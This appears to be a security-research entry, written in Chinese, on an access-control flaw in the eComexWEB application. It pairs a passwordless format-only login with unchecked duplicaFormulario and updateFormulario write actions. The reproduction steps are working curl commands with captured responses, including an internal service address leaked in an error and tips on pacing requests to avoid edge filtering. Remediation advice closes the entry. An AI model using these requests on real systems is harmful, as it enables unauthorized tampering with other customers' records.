# eComexWEB：updateFormulario / duplicaFormulario 写动作无归属校验（格式登录会话即可穿透）

> 配套条目：
> - `ecomexweb-login-format-only-anon-session-auth-bypass`（id=1076）—— 无口令格式登录，签发已认证 JSESSIONID 的原语
> - `ecomexweb-arbitrary-nro-cliente-bizdata-takeover`（id=1080）—— 同一应用的**读**数据面（列表/表单/PII）；该条目明确标注写面未执行，本条补齐写面

## 1. 漏洞本质

eComexWEB 的写动作只判断「有没有已认证 JSESSIONID」，不判断：

1. **对象归属**：会话里的客户身份与请求里的 `numeroSolicitud` 是否匹配；
2. **对象存在性**：`numeroSolicitud` 是否真实存在（`abc`、`99999999` 同样放行）；
3. **动作合法性**：空 body 也直接进入复制/更新逻辑并调用下游交易适配器。

即典型的 **BOLA / IDOR 型 broken access control**：`numeroSolicitud` 完全由请求方控制，并被原样带入业务逻辑。

配合格式登录原语（任意纯数字 `usuario` + 任意 11 位 `cuit/cuil` 即认证），匿名攻击者可以：

- 用写原语进入「复制申请」（duplica）与「更新表单」（update）业务层；
- 携带任意单据号触发业务操作，且无会话客户归属校验；
- 从 500 错误回显获取内网下游服务地址与内部服务名。

## 2. 前置条件

- 公网可达 `https://<HOST>/eComexWEB/`（本例位于 F5 BIG-IP ASM 之后，但 `/eComexWEB/*` 放行）
- 登录表单无 password/PIN/OTP 字段（只有 `usuario` / `cuit` / `cuil`）
- 任意纯数字 `usuario` + 任意 11 位 `cuit/cuil`（不需要真实客户、不需要校验位正确）
- 客户端直连：`curl --noproxy '*'`；Python `requests.Session().trust_env=False`
- **合规红线**：只用合成身份与不存在的 `numeroSolicitud`（99999999、abc、空 body）验证；不要对真实客户记录执行复制/更新

## 3. 复现步骤（实测回显）

### 步骤 1：匿名会话 + 格式登录（会话 A）

```bash
curl -sk --noproxy '*' -A "$ARTEX_UA" -c ck.txt -o login.html \
  'https://<HOST>/eComexWEB/login.action'
# 200 / 1703B / <title>Login</title>

curl -sk --noproxy '*' -A "$ARTEX_UA" -b ck.txt -c ck.txt -o post.html \
  --data 'usuario=999999999&cuit=20111111112&cuil=20111111112&action%3AvalidarAcceso=Generar+Sesion' \
  'https://<HOST>/eComexWEB/login.action'
# 200 / 1157B / <title>eComex - Consultas</title>  → 会话已认证
```

### 步骤 2：duplicaFormulario 写动作（关键命中）

```bash
curl -sk --noproxy '*' -A "$ARTEX_UA" -b ck.txt \
  -w '\n[%{http_code} %{size_download}]\n' \
  --data 'numeroSolicitud=99999999&returnUrl=%2FresultadoSolicitudes.action' \
  'https://<HOST>/eComexWEB/duplicaFormulario.action'
```

实测回显：

```
HTTP/1.1 200 OK          1526B
<title>Bandeja de Aprobacion</title>
<td class="value">Ha ocurrido un error al intentar copiar la Solicitud 99999999</td>
```

判据：**业务错误页**而非 401/404/拦截页 → 写动作已穿过鉴权闸，`numeroSolicitud` 完全可控并被带入「复制」流程。

### 步骤 3：空 body → 证明调用下游 TrxAdapter（内网信息泄露）

```bash
curl -sk --noproxy '*' -A "$ARTEX_UA" -b ck.txt \
  --data '' 'https://<HOST>/eComexWEB/duplicaFormulario.action'
```

实测回显：

```
HTTP/1.1 500 Internal Server Error   169B
Error 500: Could not connect to remote service
[{http://<INTERNAL_TRX_HOST>:9082/eComexTRN/services/TrxAdapter}TrxAdapter];
nested exception is java.lang.NullPointerException
```

判据：5xx 不是拦截证据；它说明请求确实进入了业务层并尝试调用下游交易适配器，同时泄露内网主机、端口与内部 SOAP 服务名。

### 步骤 4：updateFormulario 写入口（三种变体均放行）

```bash
for body in '' 'numeroSolicitud=abc' 'numeroSolicitud=99999999&estado=FI'; do
  curl -sk --noproxy '*' -A "$ARTEX_UA" -b ck.txt \
    -w "[%{http_code} %{size_download}]\n" --data "$body" \
    'https://<HOST>/eComexWEB/updateFormulario.action'
done
```

实测回显：三种变体均 `200`（1674 / 1674 / 1675B），`<title>Carga de Formulario</title>`，**无 401/404**，正文逐字节相同（仅 Dynatrace `rid` 变化）。

### 步骤 5：阴性对照（必做）

去掉 `-b ck.txt` 重发步骤 2、步骤 4：

```
HTTP/1.1 200 OK   33B   <h1>Acceso No Autorizado</h1>
```

证明前面的业务层放行确实来自格式登录会话，而不是应用本身匿名可写。

### 步骤 6：归属校验缺失的旁证（第二个合成身份）

用 `usuario=123456789` 新建会话 B，重放步骤 2 的同一条请求（`numeroSolicitud=99999999`）：

- 结果：`200 / 1526B`，正文与步骤 2 **逐字节相同**（仅 Dynatrace `rid/rpid` 不同）。
- 含义：两个互不相关的合成身份对被操作对象的行为一致，未见「会话客户 ↔ 单据号」绑定校验。

## 4. 判据速查

| 观察 | 结论 |
|---|---|
| 无 Cookie 打写 action → 33B `Acceso No Autorizado` | 鉴权闸存在且按会话生效（阴性对照成立） |
| 会话内 → 200 + `Ha ocurrido un error al intentar copiar la Solicitud <id>` | 写动作穿透鉴权，id 可控并进入复制逻辑 |
| 空 body → 500 + 下游 TrxAdapter 地址 | 确实进入业务层并调用下游；顺带泄露内网拓扑 |
| `numeroSolicitud=abc` / 不存在 id 均不返回 401/404 | 无对象存在性/归属前置校验（BOLA） |
| 两个不同合成身份回显完全一致 | 无「会话客户 ↔ 对象」绑定 |
| 9819B F5「Solicitud Rechazada」 | 被边缘 ASM 拦，不是应用层结论 |
| 登录后仍是 `<title>Login</title>` | 登录未成功（usuario 非纯数字 / cuit 非 11 位） |

## 5. 常见失败原因

1. **忘了 `--noproxy '*'`**（或 Python 未 `trust_env=False`）→ 代理页造出假 200/假 404，全部判据失真。
2. **Cookie 没带上**（`-b` 路径 / 域不匹配）→ 得到 33B 拒绝，误判为「已修复」。
3. **登录未成功**：`usuario` 非纯数字或 `cuit/cuil` 非 11 位。
4. **把 500 当失败**：500 是写动作进入业务层的证据，不是拦截。
5. **用真实 `numeroSolicitud` 做正控**：会造成不可逆业务状态变更，禁止；合成 id 足以证明穿透。
6. 请求过密触发 F5 风控 → 保持 ≥3s 间隔；单次 14 个请求即可完成全部判定。

## 6. 边界（重要，不要夸大）

本轮已验证：

- ✅ 写动作穿透鉴权闸（无会话 33B vs 会话 200 业务页）
- ✅ `numeroSolicitud` 由请求方完全控制并被带入复制/更新逻辑
- ✅ 无对象存在性校验、无会话客户归属校验（两个合成身份 + 非法 id）
- ✅ 空 body 触发下游 TrxAdapter 调用并泄露内网服务地址

本轮**未**验证：

- ❌ 真实客户记录可被实际复制 / 改写（需真实 `numeroSolicitud` 正控，按红线未做，属 inferred 的潜在篡改风险）

若后续获得明确授权与可回滚窗口，建议用一条自建/测试单据做正控：操作前后分别读取该单据（`cargaFormulario.action`）比对状态与记录数，确认写原语的实际破坏力。

## 7. 影响与修复

**影响**：匿名者持格式登录会话即可对任意 `numeroSolicitud` 触发复制/更新写逻辑；结合读面（id=1080），可形成「读 + 写」的完整业务面越权，存在伪造/复制他人外贸清算申请、篡改报关与付款信息的风险；500 回显还泄露内网交易适配器地址。

**修复**：

1. 登录必须校验真实凭据（口令 / 客户端证书 / 2FA），停止仅凭标识字段签发会话；
2. `updateFormulario` / `duplicaFormulario` 服务端**从会话取客户号**，与目标 `numeroSolicitud` 的归属做强制比对，并对对象存在性返回 404；
3. 写动作加 CSRF token、二次确认与完整审计；
4. 统一错误页，禁止向前端回显下游服务地址与异常栈；
5. 对 `/eComexWEB/*` 前置强认证或整体下架遗留应用。

## 8. 相关条目

- `ecomexweb-login-format-only-anon-session-auth-bypass`（id=1076）：格式登录原语
- `ecomexweb-arbitrary-nro-cliente-bizdata-takeover`（id=1080）：同应用读数据面接管（列表/表单/PII）
- OBE COMEX 预付款 BFF 未授权（id=1070）：同一业务域的另一套应用